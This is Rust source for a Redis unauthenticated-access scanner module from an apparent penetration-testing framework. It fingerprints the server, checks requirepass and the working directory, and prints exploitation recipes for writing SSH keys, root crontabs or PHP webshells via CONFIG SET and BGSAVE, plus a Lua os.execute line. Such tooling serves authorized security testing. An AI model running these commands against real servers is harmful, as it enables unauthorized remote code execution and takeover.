//! Redis Unauthenticated Access Scanner
//!
//! Detects Redis instances with no authentication, extracts server info,
//! and identifies potential exploitation vectors.
//!
//! For authorized penetration testing only.

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::{
    cfg_prompt_int_range, cfg_prompt_output_file, cfg_prompt_port, cfg_prompt_yes_no,
};
use anyhow::{Context, Result, anyhow};
use colored::Colorize;
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::time::timeout;

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "Redis Unauthenticated Access Scanner".into(),
        description: "Scans for Redis instances with no authentication. Extracts server \
            version, configuration, key count, and identifies potential exploitation \
            vectors such as writable directories and empty requirepass."
            .into(),
        authors: vec!["rustsploit contributors".into()],
        references: vec![
            "https://book.hacktricks.wiki/en/network-services-pentesting/6379-pentesting-redis.html".into(),
            "https://redis.io/docs/latest/operate/oss_and_stack/management/security/".into(),
        ],
        disclosure_date: None,
        rank: ModuleRank::Excellent,
        default_port: None,
    }
}

fn display_banner() {
    if crate::utils::is_batch_mode() {
        return;
    }
    crate::mprintln!(
        "{}",
        "╔══════════════════════════════════════════════════════════════╗".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Redis Unauthenticated Access Scanner                       ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Detects open Redis instances and extracts server info       ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "╚══════════════════════════════════════════════════════════════╝".cyan()
    );
    crate::mprintln!();
}

/// Send a Redis command and read the response
async fn redis_command(
    stream: &mut tokio::net::TcpStream,
    cmd: &str,
    timeout_dur: Duration,
) -> Result<String> {
    timeout(timeout_dur, stream.write_all(cmd.as_bytes()))
        .await
        .context("Redis write timed out")?
        .context("Failed to send Redis command")?;
    timeout(timeout_dur, stream.flush())
        .await
        .context("Redis flush timed out")?
        .context("Failed to flush Redis command")?;

    let mut buf = vec![0u8; 8192];
    let n = timeout(timeout_dur, stream.read(&mut buf))
        .await
        .context("Redis read timed out")?
        .context("Failed to read Redis response")?;

    if n == 0 {
        return Err(anyhow!("Connection closed by Redis server"));
    }

    if n == buf.len() {
        crate::mprintln!("{}", "[*] Redis response truncated at 8KB".dimmed());
    }

    Ok(String::from_utf8_lossy(buf.get(..n).unwrap_or(&[])).to_string())
}

/// Extract a value from Redis INFO output
fn extract_info_field(info: &str, field: &str) -> Option<String> {
    for line in info.lines() {
        let line = line.trim();
        if let Some(rest) = line.strip_prefix(&format!("{}:", field)) {
            return Some(rest.trim().to_string());
        }
    }
    None
}

/// Extract value from CONFIG GET response (RESP array format).
/// CONFIG GET returns: *2\r\n$N\r\nKEY\r\n$M\r\nVALUE\r\n
/// Lines: [0]="*2" [1]="$N" [2]="key" [3]="$M" [4]="value"
fn extract_config_value(response: &str) -> Option<String> {
    // A single `lines()` pass handles both \r\n and \n endings. (The old
    // code chained `split("\r\n")` with `lines()`, duplicating every line:
    // an empty value then read back as the key name itself, so an empty
    // requirepass was reported as set.)
    let lines: Vec<&str> = response
        .lines()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty())
        .collect();

    // Find value: skip RESP protocol markers (*N, $N), take the 2nd non-marker line
    let mut data_lines = Vec::new();
    for line in &lines {
        if !line.starts_with('*') && !line.starts_with('$') && !line.starts_with('-') {
            data_lines.push(*line);
        }
    }
    // data_lines[0] = key name, data_lines[1] = value. Distinguish three
    // outcomes the caller must not conflate:
    //   * `Some(v)` (v non-empty) — key present with a value;
    //   * `Some("")` — key present with an empty value (its wire line is
    //     empty, so the non-empty filter above leaves only the key line);
    //   * `None` — no data lines at all (error reply or unparseable body).
    if let Some(val) = data_lines.get(1) {
        return Some((*val).to_string());
    }
    if data_lines.len() == 1 {
        return Some(String::new());
    }
    None
}

/// Extract number from DBSIZE response (+N or :N format)
fn extract_dbsize(response: &str) -> Option<u64> {
    let trimmed = response.trim();
    if let Some(rest) = trimmed.strip_prefix(':') {
        return rest.trim().parse().ok();
    }
    if let Some(rest) = trimmed.strip_prefix('+') {
        return rest.trim().parse().ok();
    }
    None
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("redis_scanner requires a single-host target")?;

    display_banner();

    let mut outcome = ModuleOutcome::ok();

    crate::mprintln!("{}", format!("[*] Target: {}", target).cyan());

    let port = cfg_prompt_port("port", "Redis port", 6379).await?;
    let timeout_secs = u64::try_from(
        cfg_prompt_int_range("timeout", "Connection timeout (seconds)", 5, 1, 300).await?,
    )
    .context("timeout out of range")?;
    let save_results = cfg_prompt_yes_no("save_results", "Save results to file?", false).await?;
    let output_path = if save_results {
        let default_name = format!(
            "redis_scan_results_{}.txt",
            target.replace(['/', ':', '.', '[', ']', '\\'], "_")
        );
        Some(cfg_prompt_output_file("output_file", "Output file", &default_name).await?)
    } else {
        None
    };

    if ctx.prompt_only {
        return Ok(outcome);
    }
    if ctx.is_cancelled() {
        return Ok(outcome);
    }

    let timeout_dur = Duration::from_secs(timeout_secs);
    let addr = crate::utils::network::format_host_port(target, port);

    crate::mprintln!();
    crate::mprintln!("{}", format!("[*] Connecting to {}...", addr).bold());

    // Canonical TCP connect — also honors `setg src_port` (operator-configured
    // source port binding) which a raw TcpStream::connect would skip.
    ctx.rate_limit(target).await;
    let mut stream = crate::utils::network::tcp_connect_str(&addr, timeout_dur)
        .await
        .context("Failed to connect to Redis")?;

    // Step 1: PING
    crate::mprintln!("{}", "[*] Sending PING...".dimmed());
    ctx.rate_limit(target).await;
    let ping_resp = redis_command(&mut stream, "PING\r\n", timeout_dur).await?;
    let ping_ok = ping_resp.trim().starts_with("+PONG");

    if ping_ok {
        crate::mprintln!(
            "{}",
            "[+] PONG received - Redis has NO authentication!"
                .green()
                .bold()
        );
        outcome.findings.push(Finding {
            target: target.to_string(),
            kind: FindingKind::Vulnerable,
            message: format!("Redis at {} accepts unauthenticated commands", addr),
            data: Some(serde_json::json!({
                "host": target,
                "port": port,
                "service": "redis",
                "auth": "none",
            })),
        });
    } else if ping_resp.contains("-NOAUTH") || ping_resp.contains("-ERR") {
        crate::mprintln!("{}", "[-] Redis requires authentication.".yellow());
        crate::mprintln!("{}", format!("    Response: {}", ping_resp.trim()).dimmed());
        return Ok(outcome);
    } else {
        crate::mprintln!(
            "{}",
            format!("[-] Unexpected PING response: {}", ping_resp.trim()).yellow()
        );
        return Ok(outcome);
    }

    let mut report_lines: Vec<String> = Vec::new();
    report_lines.push(format!("Target: {}", addr));
    report_lines.push("Authentication: NONE (unauthenticated access)".into());

    // Step 2: INFO
    if !ctx.is_cancelled() {
        crate::mprintln!("{}", "[*] Gathering server info...".dimmed());
        ctx.rate_limit(target).await;
        match redis_command(&mut stream, "INFO\r\n", timeout_dur).await {
            Ok(info_resp) => {
                let version = crate::utils::sanitize::scrub_stored_text(
                    &extract_info_field(&info_resp, "redis_version")
                        .unwrap_or_else(|| "unknown".into()),
                );
                let clients = crate::utils::sanitize::scrub_stored_text(
                    &extract_info_field(&info_resp, "connected_clients")
                        .unwrap_or_else(|| "unknown".into()),
                );
                let memory = crate::utils::sanitize::scrub_stored_text(
                    &extract_info_field(&info_resp, "used_memory_human")
                        .unwrap_or_else(|| "unknown".into()),
                );
                let os = crate::utils::sanitize::scrub_stored_text(
                    &extract_info_field(&info_resp, "os").unwrap_or_else(|| "unknown".into()),
                );
                let tcp_port_val = crate::utils::sanitize::scrub_stored_text(
                    &extract_info_field(&info_resp, "tcp_port").unwrap_or_else(|| port.to_string()),
                );

                crate::mprintln!("{}", format!("[+] Redis version:      {}", version).green());
                crate::mprintln!("{}", format!("[+] Connected clients:  {}", clients).green());
                crate::mprintln!("{}", format!("[+] Memory usage:       {}", memory).green());
                crate::mprintln!("{}", format!("[+] OS:                 {}", os).green());
                crate::mprintln!(
                    "{}",
                    format!("[+] TCP port:           {}", tcp_port_val).green()
                );

                outcome.findings.push(Finding {
                    target: target.to_string(),
                    kind: FindingKind::Banner,
                    message: format!("Redis {} on {} (os={})", version, addr, os),
                    data: Some(serde_json::json!({
                        "host": target,
                        "port": port,
                        "version": version,
                        "os": os,
                        "memory": memory,
                    })),
                });

                report_lines.push(format!("Version: {}", version));
                report_lines.push(format!("Clients: {}", clients));
                report_lines.push(format!("Memory: {}", memory));
                report_lines.push(format!("OS: {}", os));
            }
            Err(e) => {
                crate::mprintln!("{}", format!("[!] INFO command failed: {}", e).yellow());
            }
        }
    }

    // Step 3: CONFIG GET requirepass
    if !ctx.is_cancelled() {
        crate::mprintln!("{}", "[*] Checking requirepass...".dimmed());
        ctx.rate_limit(target).await;
        match redis_command(&mut stream, "CONFIG GET requirepass\r\n", timeout_dur).await {
            Ok(resp) => match extract_config_value(&resp) {
                Some(pass_val) if pass_val.is_empty() => {
                    crate::mprintln!(
                        "{}",
                        "[+] requirepass is EMPTY - no password set!".red().bold()
                    );
                    report_lines.push("requirepass: EMPTY (no password)".into());
                }
                Some(pass_val) => {
                    let clean_pass = crate::utils::sanitize::scrub_stored_text(&pass_val);
                    crate::mprintln!(
                        "{}",
                        "[-] requirepass is set (but was bypassed via unauthenticated access)"
                            .yellow()
                    );
                    report_lines.push(format!("requirepass: set (value: {})", clean_pass));
                }
                None => {
                    // Unparseable response is NOT evidence of an empty password:
                    // report it as unknown instead of the old EMPTY verdict.
                    crate::mprintln!(
                        "{}",
                        "[!] CONFIG GET requirepass returned no parseable value - requirepass unknown"
                            .yellow()
                    );
                    report_lines
                        .push("requirepass: unknown (unparseable CONFIG GET response)".into());
                }
            },
            Err(e) => {
                crate::mprintln!(
                    "{}",
                    format!("[!] CONFIG GET requirepass failed: {}", e).yellow()
                );
            }
        }
    }

    // Step 4: CONFIG GET dir
    if !ctx.is_cancelled() {
        crate::mprintln!("{}", "[*] Checking working directory...".dimmed());
        ctx.rate_limit(target).await;
        match redis_command(&mut stream, "CONFIG GET dir\r\n", timeout_dur).await {
            Ok(resp) => {
                let dir_val = match extract_config_value(&resp) {
                    Some(v) if !v.is_empty() => crate::utils::sanitize::scrub_stored_text(&v),
                    _ => "unknown".to_string(),
                };
                crate::mprintln!("{}", format!("[+] Working directory:  {}", dir_val).green());
                report_lines.push(format!("Working directory: {}", dir_val));

                if dir_val.contains("/var") || dir_val.contains("/tmp") || dir_val.contains("/home")
                {
                    crate::mprintln!(
                        "{}",
                        "[!] Writable directory detected - potential RCE via CONFIG SET dir + dbfilename"
                            .red()
                            .bold()
                    );
                    report_lines
                        .push("EXPLOITATION: Writable dir may allow RCE via CONFIG SET".into());
                }
            }
            Err(e) => {
                crate::mprintln!("{}", format!("[!] CONFIG GET dir failed: {}", e).yellow());
            }
        }
    }

    // Step 5: DBSIZE
    if !ctx.is_cancelled() {
        crate::mprintln!("{}", "[*] Checking database size...".dimmed());
        ctx.rate_limit(target).await;
        match redis_command(&mut stream, "DBSIZE\r\n", timeout_dur).await {
            Ok(resp) => {
                if let Some(count) = extract_dbsize(&resp) {
                    crate::mprintln!("{}", format!("[+] Database keys:      {}", count).green());
                    report_lines.push(format!("Database keys: {}", count));
                } else {
                    crate::mprintln!(
                        "{}",
                        format!("[*] DBSIZE response: {}", resp.trim()).dimmed()
                    );
                }
            }
            Err(e) => {
                crate::mprintln!("{}", format!("[!] DBSIZE failed: {}", e).yellow());
            }
        }
    }

    // Summary
    crate::mprintln!();
    crate::mprintln!("{}", "=== Exploitation Vectors ===".bold().red());
    crate::mprintln!(
        "  1. Write SSH key:     CONFIG SET dir /root/.ssh; SET key <pubkey>; CONFIG SET dbfilename authorized_keys; BGSAVE"
    );
    crate::mprintln!(
        "  2. Write crontab:     CONFIG SET dir /var/spool/cron; CONFIG SET dbfilename root; SET key <cron payload>; BGSAVE"
    );
    crate::mprintln!(
        "  3. Write webshell:    CONFIG SET dir /var/www/html; CONFIG SET dbfilename shell.php; SET key <php shell>; BGSAVE"
    );
    crate::mprintln!("  4. Lua RCE (< 5.0):  EVAL \"os.execute('id')\" 0");

    // Save results
    if let Some(output_path) = output_path {
        let content = report_lines.join("\n");
        tokio::fs::write(&output_path, content)
            .await
            .with_context(|| format!("Failed to write results to {}", output_path))?;
        if let Err(e) = crate::utils::set_secure_permissions(&output_path, 0o600) {
            crate::meprintln!("[!] Failed to set file permissions: {}", e);
        }
        crate::mprintln!(
            "{}",
            format!("[+] Results saved to '{}'", output_path).green()
        );
    }

    Ok(outcome)
}

crate::register_native_module!(crate::module::Category::Scanners, "redis_scanner", native);

#[cfg(test)]
mod tests {
    use super::extract_config_value;

    #[test]
    fn extract_config_value_distinguishes_empty_from_unparseable() {
        // Key present with a value.
        let v1 = extract_config_value("*2\r\n$11\r\nrequirepass\r\n$6\r\ns3cret\r\n");
        assert_eq!(v1.as_deref(), Some("s3cret")); // audit-allow: test
        // Key present with an EMPTY value: the value line is empty on the
        // wire, so only the key line survives filtering — Some(""), not None.
        let v2 = extract_config_value("*2\r\n$11\r\nrequirepass\r\n$0\r\n\r\n");
        assert_eq!(v2.as_deref(), Some("")); // audit-allow: test
        // Error reply: no data lines at all -> None (unknown, not empty).
        assert_eq!(extract_config_value("-ERR unknown command\r\n"), None); // audit-allow: test
        assert_eq!(extract_config_value(""), None); // audit-allow: test
    }
}
